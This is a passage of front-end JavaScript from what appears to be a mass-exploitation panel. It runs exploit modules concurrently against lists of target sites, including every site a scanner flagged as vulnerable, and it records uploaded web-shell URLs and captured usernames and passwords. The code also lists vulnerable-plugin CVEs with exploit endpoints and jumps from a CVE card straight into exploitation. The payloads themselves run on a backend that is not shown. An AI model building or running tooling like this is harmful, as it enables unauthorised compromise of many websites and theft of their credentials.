    return { success: false, error: e.message };
  }
}

// single target from the card's target field
async function runModule(key) {
  const target = exVal(key, 'target');
  if (!target) return showNotification('put a target in the card first', 'error');
  return runModuleTargets(key, [target]);
}

// everything the checker flagged for this module
async function runModuleOnDetected(key) {
  const hits = detectedFor(key);
  if (!hits.length) return showNotification('nothing detected for this module', 'error');
  const targets = [...new Set(hits.map(r => r.url || r.target).filter(Boolean))];
  return runModuleTargets(key, targets);
}

async function runModuleTargets(key, targets) {
  if (exBusy) return showNotification('a run is already going', 'error');
  const mod = moduleByKey(key);
  const prog = document.getElementById(`ex-${key}-prog`);
  exBusy = true;
  clearExploitLog();
  logExploit(`>> ${mod.name} on ${targets.length} target${targets.length === 1 ? '' : 's'}`, 'head');

  let done = 0, shells = 0, fails = 0;
  const queue = [...targets];
  const worker = async () => {
    while (queue.length) {
      const t = queue.shift();
      const data = await exOne(key, t);
      done++;
      if (prog) prog.textContent = `${done}/${targets.length}`;
      if (data.success) {
        shells++;
        logExploit(`[+] ${t}\n    ${data.shell_url || '(creds only)'}${data.output ? '\n    ' + String(data.output).replace(/\s+/g, ' ').slice(0, 150) : ''}`, 'ok');
        pushExploitResult(t, key, data);
      } else {
        fails++;
        logExploit(`[-] ${t}  ${data.error || 'no shell'}`, 'bad');
      }
    }
  };
  await Promise.all(Array.from({ length: Math.min(EX_CONCURRENCY, targets.length) }, worker));

  if (prog) prog.textContent = `${shells}/${targets.length} ok`;
  exBusy = false;
  logExploit(`>> done — ${shells} success, ${fails} failed`, 'head');
  showNotification(`${mod.name}: ${shells} success / ${fails} failed`, shells ? 'success' : 'error');
  refreshModuleCounts();
}

async function runExploitForTarget(target) {
  // jump from a CVE card straight into the right module
  const r = allResults.find(x => x.target === target);
  const vuln = ((r && r.cves) || []).find(c => c.status === 'vulnerable' && moduleByKey(c.plugin));
  const key = vuln ? vuln.plugin : 'tatsu';

  document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
  const tabBtn = document.querySelector('[data-tab="exploit"]');
  if (tabBtn) tabBtn.classList.add('active');
  document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
  const pane = document.getElementById('tab-exploit');
  if (pane) pane.classList.add('active');

  const input = document.getElementById(`ex-${key}-target`);
  if (input) input.value = target;
  const card = document.querySelector(`.module[data-module="${key}"]`);
  if (card) card.scrollIntoView({ behavior: 'smooth', block: 'center' });
  await runModule(key);
}

function pushExploitResult(target, type, data) {
  const shellUrl = data.shell_url || data.shell || null;
  const result = {
    target,
    url: shellUrl || target,
    username: data.username || data.creds_user || '',
    password: data.password || '',
    status: shellUrl ? 'shell_uploaded' : 'cve_vulnerable',
    color: shellUrl ? '#ff00ff' : '#ff0044',
    capabilities: [],
    plugins_detected: [type],
    cves: data.cve ? [{ plugin: type, cve: data.cve, status: 'vulnerable' }] : [],
    shell_url: shellUrl,
    exploit_output: (data.output || '').slice(0, 4000),
    response_time: 0,
    timestamp: new Date().toISOString(),
    error: null,
  };
  addResultCard(result);
  refreshModuleCounts();
}

async function loadVulnPlugins() {
  const resultDiv = document.getElementById('vulnPluginsList');
  resultDiv.classList.add('visible');
  resultDiv.textContent = 'loading...';
  try {
    const res = await fetch(`${API_BASE}/api/vuln-plugins`);
    const data = await res.json();
    let out = '';
    for (const [key, v] of Object.entries(data.vulnerable_plugins)) {
      out += `${key.toUpperCase()} — ${v.name}\n`;
      out += `  CVE: ${v.cve}\n`;
      out += `  Desc: ${v.description}\n`;
      out += `  Affected: ${v.affected_versions}\n`;
      out += `  Endpoint: ${v.exploit_endpoint}\n\n`;
    }
    resultDiv.textContent = out || 'no reference';
  } catch (e) {
    resultDiv.textContent = `error: ${e.message}`;
  }
}


function escapeHtml(str) {
  if (str === null || str === undefined) return '';
  return String(str).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#039;');
}
function formatLabel(str) {
  if (!str) return '';
  return str.replace(/_/g,' ').replace(/\b\w/g, c => c.toUpperCase());
}
function showNotification(message, type='info') {
  document.querySelectorAll('.toast').forEach(t => t.remove());
  const toast = document.createElement('div');
  toast.className = `toast toast-${type}`;
  toast.textContent = message;
  document.body.appendChild(toast);
  setTimeout(() => {
    toast.style.transition = 'opacity .25s ease, transform .25s ease';
    toast.style.opacity = '0';
    toast.style.transform = 'translate(-50%, -8px)';
    setTimeout(() => toast.remove(), 260);
  }, 2600);
}